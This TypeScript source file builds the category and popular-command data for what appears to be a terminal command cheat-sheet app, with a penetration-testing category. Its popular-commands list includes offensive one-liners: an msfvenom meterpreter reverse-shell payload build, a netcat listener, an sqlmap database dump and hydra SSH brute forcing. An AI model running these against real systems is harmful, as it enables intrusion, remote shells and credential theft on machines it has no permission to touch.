import { COMMANDS as ROWS } from './commands'
import type { CategoryId, CommandEntry, PlatformId } from './types'

export interface Category {
  id: CategoryId
  title: string
  blurb: string
  icon:
    | 'folder'
    | 'cpu'
    | 'network'
    | 'users'
    | 'package'
    | 'code'
    | 'git'
    | 'terminal'
    | 'database'
    | 'windows'
    | 'linux'
    | 'apple'
}

export const CATEGORIES: Category[] = [
  { id: 'files', title: 'Files & directories', blurb: 'Navigate, list, copy, and manage files.', icon: 'folder' },
  { id: 'system', title: 'System & processes', blurb: 'Inspect running tasks and resources.', icon: 'cpu' },
  { id: 'networking', title: 'Networking', blurb: 'Check addresses, ports, and connectivity.', icon: 'network' },
  { id: 'users', title: 'Users & permissions', blurb: 'Manage accounts, groups, and access.', icon: 'users' },
  { id: 'packages', title: 'Packages & software', blurb: 'Install, update, and remove software.', icon: 'package' },
  { id: 'devtools', title: 'Developer tools', blurb: 'Build with editors, compilers, and runtimes.', icon: 'code' },
  { id: 'git', title: 'Git', blurb: 'Version control from the terminal.', icon: 'git' },
  { id: 'github', title: 'GitHub CLI', blurb: 'Repos, issues, PRs, and releases.', icon: 'terminal' },
  { id: 'data', title: 'Data & databases', blurb: 'Query SQL, JSON, and CSV.', icon: 'database' },
  { id: 'linux', title: 'Linux specific', blurb: 'systemd, cron, archives, and shell tricks.', icon: 'linux' },
  { id: 'windows', title: 'Windows specific', blurb: 'PowerShell and classic Windows admin tools.', icon: 'windows' },
  { id: 'macos', title: 'macOS specific', blurb: 'Homebrew, defaults, and disk utilities.', icon: 'apple' },
  { id: 'kali', title: 'Kali / Security Tools', blurb: 'Penetration testing, exploitation, recon & forensics.', icon: 'terminal' },
]

const CATEGORY_RANGES: { id: CategoryId; start: string; end: string }[] = [
  { id: 'files', start: 'pwd', end: 'tree -L 2' },
  { id: 'system', start: 'uname -a', end: 'dmesg' },
  { id: 'networking', start: 'ping google.com', end: 'nmap -sV host' },
  { id: 'users', start: 'whoami', end: 'sudo visudo' },
  { id: 'packages', start: 'sudo apt update', end: 'flatpak install app' },
  { id: 'devtools', start: 'code .', end: 'ssh-copy-id user@host' },
  { id: 'git', start: 'git --version', end: 'git fetch --prune' },
  { id: 'github', start: 'gh auth login', end: 'gh run list' },
  { id: 'data', start: 'sqlite3 db.sqlite', end: 'csvkit csvlook data.csv' },
  { id: 'linux', start: 'systemctl start nginx', end: 'xargs' },
  { id: 'windows', start: 'Get-Command', end: 'fc file1 file2' },
  { id: 'macos', start: 'brew doctor', end: 'chflags hidden file' },
  { id: 'kali', start: 'nmap -A -T4 target', end: 'john --show hash.txt' },
]

let counter = 0

function slug(s: string) {
  return s.replace(/[^a-z0-9]+/gi, '-').replace(/^-|-$/g, '').toLowerCase()
}

function build(): CommandEntry[] {
  const out: CommandEntry[] = []
  let catIndex = 0
  for (const row of ROWS) {
    const [command, what, platform = 'linux', shell = 'sh', admin] = row
    while (
      catIndex + 1 < CATEGORY_RANGES.length &&
      command === CATEGORY_RANGES[catIndex + 1].start
    ) {
      catIndex += 1
    }
    counter += 1
    const category = CATEGORY_RANGES[catIndex].id
    out.push({
      id: `${slug(command)}-${category}-${platform}-${counter}`,
      command,
      what: what || command,
      platform,
      shell: shell ?? 'sh',
      category,
      admin: admin === 'admin',
    })
  }
  return out
}

export const COMMANDS: CommandEntry[] = build()

export const PLATFORMS: { id: PlatformId; label: string }[] = [
  { id: 'linux', label: 'Linux' },
  { id: 'windows', label: 'Windows' },
  { id: 'macos', label: 'macOS' },
]

export const SHELL_LABEL: Record<string, string> = {
  sh: 'Shell',
  zsh: 'Zsh',
  cmd: 'CMD',
  powershell: 'PowerShell',
  dis: 'DISM',
  git: 'Git',
  gh: 'GitHub CLI',
  npm: 'npm',
  node: 'Node',
  python: 'Python',
  pip: 'pip',
  go: 'Go',
  cargo: 'Cargo',
  docker: 'Docker',
  kubectl: 'kubectl',
  brew: 'Homebrew',
  apt: 'APT',
  dnf: 'DNF',
  pacman: 'Pacman',
  choco: 'Chocolatey',
  winget: 'Winget',
  snap: 'Snap',
  flatpak: 'Flatpak',
  systemctl: 'systemd',
  journalctl: 'systemd',
  cron: 'Cron',
  tar: 'Tar',
  zip: 'Zip',
  unzip: 'Unzip',
  dpkg: 'dpkg',
  sqlite3: 'SQLite',
  mysql: 'MySQL',
  psql: 'Postgres',
  mongosh: 'MongoDB',
  'redis-cli': 'Redis',
  jq: 'jq',
  csvkit: 'csvkit',
  code: 'VS Code',
  gcc: 'GCC',
  javac: 'Java',
  java: 'Java',
  make: 'Make',
  vim: 'Vim',
  nano: 'Nano',
  ssh: 'SSH',
  scp: 'SCP',
  rsync: 'rsync',
  nmap: 'nmap',
  msfconsole: 'Metasploit',
  msfvenom: 'Metasploit',
  hydra: 'Hydra',
  sqlmap: 'SQLMap',
  wireshark: 'Wireshark',
  tshark: 'Wireshark',
  tcpdump: 'TCPDump',
  airmon: 'Aircrack-ng',
  airodump: 'Aircrack-ng',
  aircrack: 'Aircrack-ng',
  hashcat: 'Hashcat',
  john: 'John',
  gobuster: 'Gobuster',
  dirb: 'Dirb',
  nikto: 'Nikto',
  searchsploit: 'ExploitDB',
  netcat: 'Netcat',
  socat: 'Socat',
  burpsuite: 'BurpSuite',
  responder: 'Responder',
  enum4linux: 'Enum4linux',
  smbclient: 'SMB',
  impacket: 'Impacket',
  bettercap: 'Bettercap',
  kismet: 'Kismet',
  steghide: 'Steghide',
  binwalk: 'Binwalk',
  volatility: 'Volatility',
  autopsy: 'Autopsy',
  lynis: 'Lynis',
  chkrootkit: 'Chkrootkit',
  airgeddon: 'Airgeddon',
  tmux: 'tmux',
  screen: 'screen',
  masscan: 'Masscan',
  'arp-scan': 'arp-scan',
  netdiscover: 'Netdiscover',
  subfinder: 'Subfinder',
  amass: 'Amass',
  theharvester: 'theHarvester',
  ffuf: 'ffuf',
  whatweb: 'WhatWeb',
  wpscan: 'WPScan',
  nuclei: 'Nuclei',
  crunch: 'Crunch',
  cewl: 'CeWL',
  medusa: 'Medusa',
  aireplay: 'Aircrack-ng',
  wash: 'Wash',
  reaver: 'Reaver',
  foremost: 'Foremost',
  exiftool: 'ExifTool',
  gdb: 'GDB',
  r2: 'radare2',
  rkhunter: 'rkhunter',
  clamscan: 'ClamAV',
}

export function shellLabel(shell: string) {
  return SHELL_LABEL[shell] ?? shell
}

export function countByCategory(id: CategoryId) {
  return COMMANDS.filter((c) => c.category === id).length
}

export const COUNTS = {
  total: COMMANDS.length,
  admin: COMMANDS.filter((c) => c.admin).length,
  categories: CATEGORIES.length,
  linux: COMMANDS.filter((c) => c.platform === 'linux').length,
  windows: COMMANDS.filter((c) => c.platform === 'windows').length,
  macos: COMMANDS.filter((c) => c.platform === 'macos').length,
  all: COMMANDS.filter((c) => c.platform === 'all').length,
}

const POPULAR_KEYS = [
  'nmap -A -T4 target',
  'msfconsole',
  'msfvenom -p windows/meterpreter/reverse_tcp LHOST=ip LPORT=443 -f exe > payload.exe',
  'sqlmap -u "http://target.com/vuln.php?id=1" --dbs',
  'hydra -l admin -P wordlist.txt target ssh',
  'wireshark',
  'tcpdump -i eth0 -nnvvS',
  'hashcat -m 0 -a 0 hash.txt wordlist.txt',
  'john --wordlist=wordlist.txt hash.txt',
  'gobuster dir -u http://target.com -w common.txt',
  'nikto -h http://target.com',
  'searchsploit apache 2.4',
  'nc -lvnp 4444',
  'git status',
  'docker ps',
  'sudo apt update',
]

export const POPULAR: CommandEntry[] = POPULAR_KEYS.map((key) => COMMANDS.find((c) => c.command === key)).filter(
  (c): c is CommandEntry => Boolean(c)
)
